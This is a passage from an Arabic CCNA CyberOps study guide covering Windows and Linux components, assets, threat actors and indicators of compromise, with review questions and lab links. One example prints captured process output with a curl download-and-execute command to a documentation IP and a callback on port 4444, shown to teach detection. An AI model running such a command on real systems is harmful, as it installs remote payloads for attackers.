4. لماذا تُكتب قاعدة `ct state established,related accept` أولاً عادة؟
   <details><summary>الإجابة</summary>لتسمح بردود الاتصالات القائمة بسرعة قبل تقييم بقية القواعد، فلا تنقطع الاتصالات التي بدأها الجهاز.</details>
5. ما ملفات التعريف الثلاثة في Windows Defender Firewall؟
   <details><summary>الإجابة</summary>Domain وPrivate وPublic.</details>

#### اللابات وبنك الأسئلة

- [وحدة CCNA Cybersecurity 03: التحليل على مستوى الـ Host](../../../security/ccna-cybersecurity/03-host-based-analysis/README.md).
- الأساسيات: [2.5 تقنيات الوصول الآمن (ACL والـ Firewall) في كتاب CCST](../ccst-cybersecurity-100-160/02-network-security-concepts.md#topic-2.5).
- [Lab: Endpoint protection technologies: HIDS (file integrity and log rules), antimalware (signatures, YARA, predictive scoring) and host firewalls](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-01-endpoint-protection-technologies/README.md) — المستوى الأساسي.
- [Lab: Troubleshooting endpoint protection: host firewall rule order and policy, AV signature and exclusion faults, YARA rule tuning and FIM scope](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-06-hids-av-hostfw-tuning/README.md) — المستوى المتوسط.
- [Lab: Endpoint defense in depth: purple-team replay against firewall, ASR, antimalware, application control, HIDS and log forwarding](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-11-endpoint-defense-in-depth/README.md) — المستوى المتقدم.
- بنك الأسئلة: [22 سؤالاً تدريبياً أصلياً لهذا الموضوع](../../../questions/ccnacbr-200-201-v1.2/3.1.c.yaml)، وتظهر أيضاً في [محاكي الامتحانات](../../../exam/index.html).

<a id="topic-3.2"></a>
### 3.2 — مكونات نظام التشغيل في سيناريو (Identify components of an operating system, such as Windows and Linux, in a given scenario)

#### الشرح

يطلب هذا الهدف أن تتعرف على مكونات Windows وLinux عندما تظهر في سجل أو تنبيه أو مخرجات أمر، لأن المهاجم يستغل هذه المكونات نفسها. لن يسألك الامتحان عن برمجة النواة، بل عن أشياء مثل: ما هذه العملية؟ هل هذا المسار طبيعي؟ ما الذي يعنيه مفتاح الـ Registry هذا؟

**المفاهيم المشتركة:**

- **النواة (Kernel)** ووضعا التشغيل: **وضع النواة (Kernel mode)** بصلاحيات كاملة على الـ Hardware، و**وضع المستخدم (User mode)** حيث تعمل التطبيقات معزولة. البرامج الضارة التي تصل إلى وضع النواة (Rootkits أو مشغلات Drivers ضارة) هي الأخطر.
- **العملية (Process)** برنامج قيد التشغيل لها معرف (PID) وعملية أب (PPID) وحساب تعمل به. و**الخيط (Thread)** وحدة التنفيذ داخل العملية. و**الخدمة (Service)** في Windows أو **الـ Daemon** في Linux عملية تعمل في الخلفية بلا مستخدم تفاعلي.
- **الذاكرة الافتراضية (Virtual memory):** لكل عملية فضاء عناوين خاص؛ وحقن الكود (Process injection) يعني الكتابة في فضاء عملية أخرى.

**مكونات Windows التي يجب أن تعرفها:**

| المكون | الوصف | لماذا يهم المحلل |
|---|---|---|
| `System` (PID 4) و`smss.exe` | النواة ومدير الـ Sessions | أي `smss.exe` خارج System32 مريب |
| `csrss.exe`، `wininit.exe`، `winlogon.exe` | عمليات النظام الأساسية | تقليد أسمائها حيلة شائعة (مثل `scvhost.exe`) |
| `services.exe` → `svchost.exe` | مدير الخدمات ومستضيف الخدمات | `svchost.exe` أبوه الطبيعي `services.exe` فقط |
| `lsass.exe` | سلطة الأمان المحلية، تحفظ بيانات الاعتماد في الذاكرة | هدف سرقة كلمات المرور (Credential dumping) |
| `explorer.exe` | واجهة المستخدم | أبو معظم برامج المستخدم |
| الـ Registry: `HKLM`، `HKCU`، `HKU`، `HKCR`، `HKCC` | قاعدة بيانات الإعدادات | مفاتيح `Run`/`RunOnce` وخدمات `HKLM\SYSTEM\CurrentControlSet\Services` للبقاء |
| WMI | منظومة إدارة النظام (Windows Management Instrumentation) | تنفيذ عن بعد واشتراكات أحداث للبقاء |
| نظام الملفات NTFS | صلاحيات ACL و Alternate Data Streams | إخفاء بيانات في ADS |
| سجلات الأحداث: Security وSystem وApplication | ملفات `.evtx` | المصدر الأساسي للأدلة (انظر 3.5) |

**مكونات Linux:**

| المكون | الوصف | لماذا يهم المحلل |
|---|---|---|
| `init`/`systemd` (PID 1) | أول عملية وأبو الخدمات | وحدات systemd جديدة = آلية بقاء |
| `/etc/passwd` و`/etc/shadow` | الحسابات وكلمات المرور المجزأة | حساب جديد بـ UID 0 خطير جداً |
| `/var/log/` (auth.log أو secure، syslog أو messages، journald) | السجلات | تسجيل الدخول و`sudo` |
| `/proc` | نظام ملفات افتراضي يعرض العمليات والنواة | `/proc/<PID>/exe` يكشف الملف الحقيقي للعملية |
| `cron` و`/etc/cron.*` و`crontab` | المهام المجدولة | بقاء شائع |
| الصلاحيات `rwx`، والبت SUID/SGID | التحكم في الوصول | ملف SUID جديد قد يُستخدم لرفع الصلاحيات |
| `/tmp` و`/dev/shm` | مجلدات قابلة للكتابة للجميع | مكان مفضل لتنزيل الأدوات |

```mermaid
flowchart TD
    W["wininit.exe"] --> SV["services.exe"] --> SH["svchost.exe -k netsvcs"]
    W --> L["lsass.exe"]
    WL["winlogon.exe"] --> UI["userinit.exe"] --> EX["explorer.exe"] --> APP["برامج المستخدم"]
```

#### مثال عملي

محلل يرى هذه المخرجات على Server Linux (مخرجات تمثيلية):

```text
$ ps -eo pid,ppid,user,cmd --sort=pid | tail -4
  1822     1 root     /usr/sbin/sshd -D
  2410  2398 www-data sh -c curl -s http://203.0.113.50/k -o /dev/shm/.k; chmod +x /dev/shm/.k
  2415     1 www-data /dev/shm/.k -c 203.0.113.50:4444
  2477  1822 root     sshd: analyst [priv]
$ ls -l /proc/2415/exe
lrwxrwxrwx 1 www-data www-data 0 Mar 14 10:21 /proc/2415/exe -> /dev/shm/.k (deleted)
```

التحليل: حساب خدمة الويب `www-data` شغل Shell نزّل ملفاً مخفياً (اسمه يبدأ بنقطة) إلى `/dev/shm` (نظام ملفات في الذاكرة RAM)، ثم شغله وحُذف الملف من القرص (`(deleted)`) لكن العملية ما زالت حية وتتصل بـ Port 4444. هذه مكونات: حساب خدمة، ومجلد قابل للكتابة، وعملية يتيمة أبوها `1`، و`/proc` كشف الحقيقة. وفي Windows يقابله مثلاً `winword.exe` أباً لـ `powershell.exe -enc ...`.

#### الأخطاء الشائعة

- **الحكم على العملية باسمها فقط:** `svchost.exe` في `C:\Users\Public\` ليس عملية نظام؛ تحقق من المسار والأب والتوقيع.
- **نسيان أن `lsass.exe` هدف** وأن أي عملية تفتح ذاكرته بصلاحيات قراءة كاملة تستحق التحقيق.
- **الخلط بين `HKLM` (للجهاز كله) و`HKCU` (للمستخدم الحالي فقط)**.
- **حذف ملف ضار يعمل في Linux وظن أنه انتهى:** العملية تبقى حية حتى تُقتل.
- **تجاهل `/dev/shm` و`/tmp`** عند البحث عن أدوات المهاجم.

#### استكشاف الأعطال

1. **عملية مشبوهة على Windows:** استخدم `Get-CimInstance Win32_Process | Select ProcessId,ParentProcessId,Name,ExecutablePath,CommandLine` وقارن المسار والأب بالطبيعي.
2. **اتصال مجهول:** `netstat -ano` (Windows) أو `ss -tulpn` (Linux) لربط الـ Port بالـ PID ثم بالبرنامج.
3. **بقاء بعد إعادة التشغيل:** افحص مفاتيح Run، والمهام المجدولة، والخدمات (Windows)، ووحدات systemd وcron و`~/.bashrc` (Linux).
4. **ملف حُذف والعملية تعمل:** انسخ الملف من `/proc/<PID>/exe` قبل قتل العملية للحفاظ على العينة.

#### نقاط مهمة للامتحان

- اعرف الأب الطبيعي: `svchost.exe` ← `services.exe`؛ `explorer.exe` ← `userinit.exe`؛ وفي Linux معظم الخدمات ← `systemd` (PID 1).
- `lsass.exe` يحفظ بيانات الاعتماد وهو هدف سرقتها.
- مفاتيح `HKLM\Software\Microsoft\Windows\CurrentVersion\Run` و`HKCU\...\Run` آلية بقاء كلاسيكية.
- في Linux: `/etc/shadow` للتجزئات، و`/var/log/auth.log` (Debian/Ubuntu) أو `/var/log/secure` (RHEL) لتسجيل الدخول.
- وضع النواة أعلى صلاحية؛ والـ Rootkit يعمل فيه ليخفي نفسه.

#### أسئلة مراجعة

1. ظهرت عملية `svchost.exe` أبوها `explorer.exe` ومسارها `C:\Users\bob\AppData\Roaming\`. ما تقييمك؟
   <details><summary>الإجابة</summary>مريبة جداً: `svchost.exe` الحقيقي في `C:\Windows\System32` وأبوه `services.exe`؛ هذه برمجية تتنكر باسم عملية نظام.</details>
2. ما أهمية `/proc/<PID>/exe` في التحقيق؟
   <details><summary>الإجابة</summary>يشير إلى الملف التنفيذي الحقيقي للعملية، ويسمح بنسخه حتى لو حُذف من القرص.</details>
3. أين تجد محاولات تسجيل الدخول عبر SSH في Ubuntu وفي RHEL؟
   <details><summary>الإجابة</summary>Ubuntu/Debian في `/var/log/auth.log`، وRHEL في `/var/log/secure` (أو عبر `journalctl -u sshd`).</details>
4. لماذا يستهدف المهاجمون `lsass.exe`؟
   <details><summary>الإجابة</summary>لأنه يحفظ في ذاكرته بيانات اعتماد المستخدمين (تجزئات وتذاكر Kerberos وأحياناً كلمات مرور)، فتفريغها يسمح بانتحال الحسابات.</details>
5. حساب جديد في `/etc/passwd` قيمة UID فيه 0. ما معناه؟
   <details><summary>الإجابة</summary>حساب بصلاحيات root كاملة؛ وجوده دون تغيير موثق مؤشر اختراق خطير وآلية بقاء.</details>

#### اللابات وبنك الأسئلة

- [وحدة CCNA Cybersecurity 03: التحليل على مستوى الـ Host](../../../security/ccna-cybersecurity/03-host-based-analysis/README.md).
- الأساسيات: [3.1 مفاهيم أمن أنظمة التشغيل](../ccst-cybersecurity-100-160/03-endpoint-security.md#topic-3.1) و[3.2 أدوات الأجهزة الطرفية](../ccst-cybersecurity-100-160/03-endpoint-security.md#topic-3.2) في كتاب CCST.
- [Lab: Operating system components for analysts: Windows and Linux processes, services, registry, scheduled tasks, cron, users, sockets and /proc](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-02-os-components-windows-linux/README.md) — المستوى الأساسي.
- [Lab: Endpoint persistence investigation on Linux and Windows: systemd, cron, profiles, SSH keys, ld.so.preload, SUID, Run keys, tasks, services and WMI](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-07-endpoint-persistence-investigation/README.md) — المستوى المتوسط.
- [Lab: Host incident investigation and attribution: web shell to cryptominer on a Linux server with a misleading handover](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-10-host-incident-investigation-attribution/README.md) — المستوى المتقدم.
- [Lab: Endpoint defense in depth: purple-team replay against firewall, ASR, antimalware, application control, HIDS and log forwarding](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-11-endpoint-defense-in-depth/README.md) — المستوى المتقدم.
- بنك الأسئلة: [22 سؤالاً تدريبياً أصلياً لهذا الموضوع](../../../questions/ccnacbr-200-201-v1.2/3.2.yaml)، وتظهر أيضاً في [محاكي الامتحانات](../../../exam/index.html).

<a id="topic-3.3.a"></a>
### 3.3.a — الأصول (Assets)

#### الشرح

هذا الموضوع والأربعة التي بعده تحت الهدف 3.3 «صِف دور الإسناد (Attribution) في التحقيق». **الإسناد** هو الإجابة عن أسئلة: **ماذا** استُهدف، و**من** فعل ذلك، و**بأي دليل** نعرف، و**هل الدليل موثوق** أمام الإدارة أو القضاء. والإسناد على مستوى SOC لا يعني دائماً تسمية دولة أو مجموعة بعينها؛ كثيراً ما يكفي ربط النشاط بحساب أو جهاز أو أداة أو حملة معروفة لاتخاذ قرار الاحتواء.

أول عنصر في الإسناد هو **الأصل (Asset)**: أي شيء له قيمة للمؤسسة ويحتاج حماية. يشمل ذلك الـ Hardware (Servers، حواسيب، أجهزة شبكة، هواتف)، والبرمجيات والتطبيقات، والبيانات (قواعد الزبائن، الملكية الفكرية)، والهويات والحسابات، والخدمات السحابية، وحتى الأشخاص والسمعة. في التحقيق، الأصل هو **الضحية** في نموذج الماس (Diamond Model — انظر 5.10)، وتحديده بدقة يجيب عن:

- **ما الأصل المتأثر؟** الاسم، والعنوان، والمالك، والموقع، والدور (Server ويب؟ Domain Controller؟).
- **ما قيمته وحساسيته؟** هل يحمل بيانات شخصية أو صحية أو مالية (انظر 5.9)؟ هل هو أصل حرج (Critical asset)؟
- **ما الذي يعتمد عليه؟** تعطيل Domain Controller يختلف كلياً عن حاسوب في قاعة تدريب.
- **من المسؤول عنه؟** مالك الأصل (Asset owner) هو من يقرر قبول خطر العزل أو الإيقاف.

**لماذا الأصل مهم للإسناد؟** لأن **نوع الأصل المستهدف يكشف نية المهاجم**: استهداف Servers الأبحاث يوحي بتجسس صناعي، واستهداف أنظمة الدفع يوحي بدافع مالي، واستهداف واجهات الويب العامة بشعارات يوحي بناشط سياسي (Hacktivist). كما أن ربط العنوان IP في التنبيه بأصل حقيقي يحتاج **جرد أصول (Asset inventory)** محدثاً وسجلات DHCP والـ DNS، لأن العنوان قد يتغير بين الأجهزة خلال اليوم.

| مصدر معلومات الأصل | ما يعطيه | ملاحظة تحقيقية |
|---|---|---|
| CMDB / جرد الأصول | المالك، الدور، الأهمية، الموقع | قد يكون قديماً؛ تحقق |
| سجلات DHCP | أي MAC حصل على أي IP ومتى | ضروري للعناوين الديناميكية |
| الـ DNS والـ Active Directory | اسم الجهاز والحساب | سجلات PTR قد لا تكون محدثة |
| الـ EDR / إدارة الأجهزة | المستخدم المسجل والبرمجيات | يربط العملية بالجهاز |
| جدول الـ ARP / الـ MAC address table | Port الـ Switch | يحدد المكان الفيزيائي |
| تصنيف البيانات | حساسية ما على الأصل | يحدد التزامات الإبلاغ |

```mermaid
flowchart LR
    IP["تنبيه: 10.10.20.15"] --> DHCP["سجل DHCP: MAC 00:50:56:aa:00:15"]
    DHCP --> SW["جدول MAC: Gi1/0/12"]
    DHCP --> AD["AD/DNS: FIN-PC-015"]
    AD --> CMDB["CMDB: مالية، مالك: قسم الحسابات، أهمية: عالية"]
    CMDB --> DEC["قرار: أولوية عالية + إشعار المالك"]
```

#### مثال عملي

تنبيه الساعة 10:15 يذكر أن `10.10.20.15` اتصل بنطاق معروف بالضرر. المحلل يحدد الأصل:

```text
# DHCP server log (representative)
2026-03-14 08:02:11 Assign 10.10.20.15 MAC 005056aa0015 Host FIN-PC-015.corp.example.com Lease 8h
# Switch
SW-FIN# show mac address-table address 0050.56aa.0015
          Mac Address Table
-------------------------------------------
Vlan    Mac Address       Type        Ports
----    -----------       --------    -----
  20    0050.56aa.0015    DYNAMIC     Gi1/0/12
```

ثم من الـ CMDB: الجهاز `FIN-PC-015` في قسم المالية، المستخدم الأساسي محاسب، يحمل برنامج المدفوعات، وتصنيفه «عالي الأهمية». النتيجة: أولوية الحادثة ترتفع، ويُبلغ مالك الأصل قبل العزل، ويُراجع وصول الجهاز إلى نظام المدفوعات.

#### الأخطاء الشائعة

- **التحقيق في عنوان IP لا في جهاز:** مع DHCP قد يكون العنوان لجهاز آخر في وقت التنبيه؛ ارجع إلى السجل في **وقت الحدث**.
- **جرد أصول ناقص** يترك أجهزة «ظل» (Shadow IT) خارج المراقبة.
- **إهمال الأصول غير المادية:** الحسابات السحابية ومفاتيح API أصول أيضاً.
- **عزل أصل حرج دون التنسيق مع مالكه** فيتوقف عمل أهم من الحادثة نفسها.
- **مساواة كل الأصول في الأولوية** بدلاً من ربط الخطورة بقيمة الأصل.

#### استكشاف الأعطال

1. **لا تجد العنوان في الجرد:** ابحث في سجلات DHCP ووحدة الـ VPN والـ NAT (قد يكون العنوان مترجماً من عنوان داخلي آخر).
2. **اسم الجهاز في الـ DNS لا يطابق الواقع:** تحقق من وقت آخر تحديث لسجل PTR وقارن بالـ EDR.
3. **الأصل يظهر في موقعين:** قد يكون عنوان MAC منتحلاً أو جهازاً افتراضياً منقولاً؛ قارن Ports الـ Switch والأوقات.
4. **لا يُعرف مالك الأصل:** صعّد إلى إدارة الـ IT وسجل ذلك كفجوة في الإعداد (Preparation).

#### نقاط مهمة للامتحان

- الأصل هو أي شيء ذي قيمة: Hardware وبرمجيات وبيانات وهويات وخدمات.
- في نموذج الماس الأصل هو «الضحية» (Victim).
- نوع الأصل المستهدف يساعد على استنتاج دافع المهاجم.
- ربط العنوان بالأصل يحتاج DHCP والـ DNS والجرد والـ MAC address table في وقت الحدث.
- قيمة الأصل وحساسيته تحدد أولوية الحادثة.

#### أسئلة مراجعة

1. لماذا لا يكفي عنوان IP لتحديد الأصل المتأثر في شبكة تستخدم DHCP؟
   <details><summary>الإجابة</summary>لأن العنوان يُعاد توزيعه بين الأجهزة؛ يجب الرجوع إلى سجل DHCP في وقت الحدث لمعرفة الـ MAC واسم الجهاز.</details>
2. ما دور الأصل في نموذج الماس؟
   <details><summary>الإجابة</summary>يمثل ركن «الضحية» (Victim)، أي الشخص أو الأصل المستهدف.</details>
3. مهاجم استهدف Servers تصاميم المنتجات حصرياً. ماذا يوحي ذلك عن دافعه؟
   <details><summary>الإجابة</summary>تجسس صناعي أو سرقة ملكية فكرية.</details>
4. ما المصدر الذي يحدد الـ Port الفيزيائي الذي يتصل به جهاز؟
   <details><summary>الإجابة</summary>جدول عناوين MAC في الـ Switch (`show mac address-table`).</details>
5. لماذا يجب إشراك مالك الأصل قبل عزل جهاز حرج؟
   <details><summary>الإجابة</summary>لأن العزل قد يوقف عملاً حرجاً؛ مالك الأصل يوازن أثر التوقف مقابل خطر استمرار الاختراق ويتخذ القرار المسؤول.</details>

#### اللابات وبنك الأسئلة

- [وحدة CCNA Cybersecurity 03: التحليل على مستوى الـ Host](../../../security/ccna-cybersecurity/03-host-based-analysis/README.md).
- الأساسيات: [3.3 جرد الأصول في كتاب CCST](../ccst-cybersecurity-100-160/03-endpoint-security.md#topic-3.3).
- [Lab: Attribution and chain of custody: assets, threat actors, indicators of compromise vs attack, evidence intake and integrity](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-04-attribution-chain-of-custody/README.md) — المستوى الأساسي.
- [Lab: SIEM and SOAR log interpretation: alerts, enrichment and playbook decisions - troubleshoot a playbook that auto-closed a compromise](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-08-siem-soar-log-interpretation/README.md) — المستوى المتوسط.
- [Lab: Host incident investigation and attribution: web shell to cryptominer on a Linux server with a misleading handover](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-10-host-incident-investigation-attribution/README.md) — المستوى المتقدم.
- بنك الأسئلة: [22 سؤالاً تدريبياً أصلياً لهذا الموضوع](../../../questions/ccnacbr-200-201-v1.2/3.3.a.yaml)، وتظهر أيضاً في [محاكي الامتحانات](../../../exam/index.html).

<a id="topic-3.3.b"></a>
### 3.3.b — الجهة المهاجمة (Threat actor)

#### الشرح

**الجهة المهاجمة (Threat actor)** هي الشخص أو المجموعة أو المنظمة التي تنفذ النشاط الضار أو تقف وراءه. في نموذج الماس هي ركن **الخصم (Adversary)**. وتحديد نوعها يساعد في توقع خطوتها التالية وتحديد مستوى الاستجابة وجهات الإبلاغ.

**الأنواع الرئيسية ودوافعها:**

| النوع | الدافع | الموارد والمهارة | مثال على السلوك |
|---|---|---|---|
| مجموعات مدعومة من دول (Nation-state / APT) | تجسس، تخريب، تأثير جيوسياسي | عالية جداً وصبر طويل | بقاء خفي لأشهر، أدوات مخصصة، Zero-day |
| الجريمة المنظمة (Cybercriminals) | المال | عالية، نموذج أعمال | برامج فدية، سرقة بطاقات، احتيال البريد (BEC) |
| الناشطون (Hacktivists) | أيديولوجيا وقضايا عامة | متوسطة | تشويه مواقع، DDoS، تسريب |
| التهديد الداخلي (Insider) | انتقام، مال، إهمال | وصول مشروع واسع | نسخ بيانات قبل الاستقالة |
| الهواة (Script kiddies) | فضول، شهرة | منخفضة، أدوات جاهزة | فحص واسع عشوائي واستغلال ثغرات معروفة |
| مجموعات الإرهاب السيبراني | إثارة الخوف | متفاوتة | استهداف بنى تحتية |
| المنافسون/التجسس الصناعي | ميزة تجارية | متوسطة إلى عالية | سرقة تصاميم وعروض |

ويُستخدم مصطلح **APT (Advanced Persistent Threat)** لمجموعة متقدمة ومستمرة تستهدف جهة بعينها لفترة طويلة. وتُعطى المجموعات أسماء مختلفة عند كل مورد (تسمية Mandiant بأرقام APT، وتسميات Microsoft بأسماء ظواهر الطقس، ومصفوفة MITRE ATT&CK بمعرفات مثل G0007)، فالمجموعة الواحدة قد تحمل عدة أسماء.

**على أي أساس ننسب النشاط إلى جهة؟** نادراً ما يُعتمد على دليل واحد. الإسناد يجمع:

- **الأساليب والتقنيات والإجراءات (TTPs):** كيف يعمل المهاجم (مثلاً: تصيد بمرفق ISO ثم DLL sideloading). هذه أصعب تغييراً من العناوين.
- **البنية التحتية (Infrastructure):** نطاقات وعناوين C2 وشهادات TLS ومسجلي النطاقات.
- **الأدوات والبرمجيات (Capabilities):** عائلة برمجية ضارة معروفة، وأنماط الكود.
- **الضحايا والتوقيت:** القطاع المستهدف، وساعات النشاط (المنطقة الزمنية)، ولغة النصوص في الأدوات.
- **استخبارات التهديدات (Threat intelligence):** تقارير موثوقة ومنصات مشاركة مثل STIX/TAXII.

**تحذير مهني:** الإسناد إلى جهة بعينها صعب وقابل للتضليل؛ المهاجمون يزرعون **أعلاماً كاذبة (False flags)**: كلمات بلغة أخرى، أو أدوات مسروقة من مجموعة أخرى. لذا يعبر المحللون عن الإسناد **بدرجة ثقة** (منخفضة/متوسطة/عالية) لا بيقين. وفي العمل اليومي للـ SOC، قيمة معرفة الجهة في **التنبؤ بالخطوة التالية**: إن كانت عصابة فدية معروفة، فالأولوية لحماية الـ Backups ومراقبة أدوات التشفير.

```mermaid
flowchart LR
    E["أدلة: IOC + TTP + بنية تحتية + ضحايا"] --> TI["مقارنة باستخبارات التهديدات"]
    TI --> H["فرضية: الجهة X"]
    H --> C{"درجة الثقة"}
    C --> LOW["منخفضة: تشابه أداة فقط"]
    C --> HIGH["عالية: TTPs + بنية + أداة متطابقة"]
```

#### مثال عملي

ملخص تحقيق (مثال تعليمي) يوضح بناء فرضية إسناد:

| الملاحظة | الدليل | ما يشير إليه |
|---|---|---|
| تصيد بمرفق `.iso` يحوي `.lnk` | Gateway البريد وسجل العمليات | تقنية شائعة لدى عدة عصابات بعد حظر الماكرو |
| أداة تحكم عن بعد تتصل بـ `198.51.100.23:443` كل 60 ثانية ± 10% | NetFlow وسجل الـ Proxy | نمط Beacon لأداة C2 تجارية |
| أداة نسخ سريع للملفات إلى تخزين سحابي | سجل الـ EDR | سرقة بيانات قبل التشفير (ابتزاز مزدوج) |
| ملاحظة فدية بنص معروف | القرص | عائلة فدية بعينها |

الاستنتاج: «نشاط متسق بثقة **متوسطة** مع عصابة فدية تعمل بنموذج برامج الفدية كخدمة (RaaS)؛ الدافع مالي». هذا يكفي لتفعيل خطة الفدية والتواصل مع الشؤون القانونية، دون ادعاء معرفة الأشخاص بعينهم.

#### الأخطاء الشائعة

- **الإسناد بناءً على عنوان IP المصدر وحده:** المهاجمون يستخدمون أجهزة مخترقة وVPN وTor.
- **الإسناد بناءً على لغة نص في البرمجية**، وهي سهلة التزييف.
- **إغفال التهديد الداخلي** والتركيز على الخارج فقط.
- **عرض الإسناد كيقين** في التقرير دون ذكر درجة الثقة.
- **الانشغال بـ«من؟» قبل الاحتواء:** الاحتواء أولاً، والإسناد يتعمق بالتوازي.

#### استكشاف الأعطال

1. **أدلة متضاربة تشير إلى جهتين:** افصل بين ما يمكن تزييفه بسهولة (لغة، أدوات عامة) وما يصعب (TTPs متسقة وبنية تحتية مشتركة)، وخفض درجة الثقة.
2. **العنوان المهاجم يتبع مزود سحابة كبير:** اطلب من فريقك تقديم بلاغ إساءة استخدام عبر القنوات الرسمية، ولا تستنتج هوية المهاجم من المزود.
3. **نشاط من حساب موظف:** لا تفترض الخيانة؛ تحقق أولاً من سرقة الحساب (تسجيل دخول من موقع غير معتاد، MFA مرفوض).
4. **لا تطابق مع أي استخبارات:** وثّق المؤشرات وشاركها عبر قنوات المشاركة الموثوقة، فقد تكون جهة جديدة.

#### نقاط مهمة للامتحان

- الجهة المهاجمة = الخصم (Adversary) في نموذج الماس.
- الأنواع: دول/APT، جريمة منظمة، ناشطون، داخليون، هواة؛ ولكل دافع.
- الإسناد يعتمد على TTPs والبنية التحتية والأدوات والضحايا معاً، ويُعبَّر عنه بدرجة ثقة.
- الأعلام الكاذبة تجعل الإسناد إلى جهة بعينها صعباً.
- معرفة الجهة تساعد في توقع خطوتها التالية.

#### أسئلة مراجعة

1. ما الفرق بين APT وعصابة جريمة إلكترونية من حيث الدافع والسلوك؟
   <details><summary>الإجابة</summary>الـ APT دافعها غالباً التجسس أو التخريب وتبقى خفية لفترات طويلة؛ والعصابة دافعها المال وتسعى غالباً إلى نتيجة سريعة كالفدية أو سرقة البيانات للبيع.</details>
2. لماذا لا يُعتمد على عنوان IP المهاجم في الإسناد؟
   <details><summary>الإجابة</summary>لأنه غالباً جهاز وسيط مخترق أو خدمة VPN/Tor أو بنية سحابية مؤجرة، ولا يدل على الهوية الحقيقية.</details>
3. ما «العلم الكاذب»؟
   <details><summary>الإجابة</summary>أدلة يزرعها المهاجم عمداً لتضليل المحققين ونسب الهجوم إلى جهة أخرى.</details>
4. موظف ينسخ ملفات الزبائن إلى قرص USB قبل استقالته بيومين. ما نوع الجهة؟
   <details><summary>الإجابة</summary>تهديد داخلي (Insider threat) خبيث.</details>
5. لماذا تُعد TTPs أقوى أساس للإسناد من الـ Hashes؟
   <details><summary>الإجابة</summary>لأن تغيير الـ Hash أو العنوان سهل جداً، أما تغيير أسلوب العمل والتقنيات فيتطلب جهداً كبيراً من المهاجم، فتبقى ثابتة نسبياً.</details>

#### اللابات وبنك الأسئلة

- [وحدة CCNA Cybersecurity 03: التحليل على مستوى الـ Host](../../../security/ccna-cybersecurity/03-host-based-analysis/README.md).
- الأساسيات: [5.2 التحليل الجنائي وإسناد الهجمات في كتاب CCST](../ccst-cybersecurity-100-160/05-incident-handling.md#topic-5.2).
- [Lab: Attribution and chain of custody: assets, threat actors, indicators of compromise vs attack, evidence intake and integrity](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-04-attribution-chain-of-custody/README.md) — المستوى الأساسي.
- [Lab: SIEM and SOAR log interpretation: alerts, enrichment and playbook decisions - troubleshoot a playbook that auto-closed a compromise](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-08-siem-soar-log-interpretation/README.md) — المستوى المتوسط.
- [Lab: Host incident investigation and attribution: web shell to cryptominer on a Linux server with a misleading handover](../../../security/ccna-cybersecurity/03-host-based-analysis/labs/ccnacbr-lab-03-10-host-incident-investigation-attribution/README.md) — المستوى المتقدم.
- بنك الأسئلة: [22 سؤالاً تدريبياً أصلياً لهذا الموضوع](../../../questions/ccnacbr-200-201-v1.2/3.3.b.yaml)، وتظهر أيضاً في [محاكي الامتحانات](../../../exam/index.html).

<a id="topic-3.3.c"></a>
### 3.3.c — مؤشرات الاختراق (Indicators of compromise)

#### الشرح

**مؤشر الاختراق (IOC — Indicator of Compromise)** أثر جنائي يدل على أن اختراقاً **قد حدث**. هو دليل «بعد الواقعة» (Reactive) يمكن البحث عنه في الأجهزة والسجلات والشبكة. أمثلته الكلاسيكية:

- **ذرية (Atomic):** قيم لا تتجزأ: عنوان IP، اسم نطاق، عنوان بريد مرسل، URL.
- **محسوبة (Computed):** مشتقة من البيانات: Hash ملف (MD5، SHA-1، SHA-256)، أو بصمة JA3/JA4 لـ TLS Client، أو نمط تعبير نمطي.
- **سلوكية (Behavioral):** مجموعة ملاحظات تصف نشاطاً، مثل «إنشاء حساب مسؤول جديد ثم مسح سجل الأمان».

وتشمل الأمثلة العملية: Hash لبرنامج ضار، ونطاقات C2، ومفاتيح Registry غير معتادة، وملفات في مسارات غريبة، وحجم صادر كبير غير مبرر، وطلبات DNS لنطاقات عشوائية الشكل، وتسجيلات دخول في ساعات غريبة أو من دول غير متوقعة، وزيادة محاولات تسجيل الدخول الفاشلة، وحسابات جديدة ذات صلاحيات.

**هرم الألم (Pyramid of Pain):** نموذج شهير (من David Bianco) يرتب المؤشرات حسب صعوبة تغييرها على المهاجم، وبالتالي قيمتها للمدافع:

| المستوى (من الأسفل) | المؤشر | صعوبة تغييره على المهاجم |
|---|---|---|
| 1 | قيم الـ Hash | تافهة: بايت واحد يغير الـ Hash |
| 2 | عناوين IP | سهلة |
| 3 | أسماء النطاقات | بسيطة |
| 4 | آثار الشبكة والـ Host (User-Agent، مسارات، مفاتيح) | مزعجة |
| 5 | الأدوات | تحتاج جهداً كبيراً |
| 6 | الـ TTPs | الأصعب: تغيير أسلوب العمل كله |

**صيغ مشاركة المؤشرات:** **STIX** (لغة وصف بنيوية للاستخبارات) تُنقل عبر **TAXII** (بروتوكول التبادل)، و**OpenIOC**، وقواعد **YARA** للملفات، و**Sigma** للسجلات، وتواقيع **Snort/Suricata** للشبكة. ومنصات مثل MISP تجمعها. وCisco Talos مصدر استخبارات تغذي منتجات Cisco.

**دورة حياة المؤشر:** المؤشرات الذرية **تتقادم بسرعة**: عنوان C2 قد يُستعمل لأيام ثم ينتقل إلى ضحية بريئة تشغل خدمة سحابية. لذا يجب أن يكون لكل مؤشر تاريخ ومصدر ودرجة ثقة ومدة صلاحية.

```mermaid
flowchart LR
    F["حادثة مؤكدة"] --> X["استخراج IOCs: Hash، نطاق، IP، مسار"]
    X --> H["بحث (Sweep) في كل الأجهزة والسجلات"]
    H --> N["أجهزة أخرى مصابة؟"]
    X --> B["حظر في الـ Firewall والـ Proxy والـ EDR"]
    X --> S["مشاركة عبر STIX/TAXII"]
```

#### مثال عملي

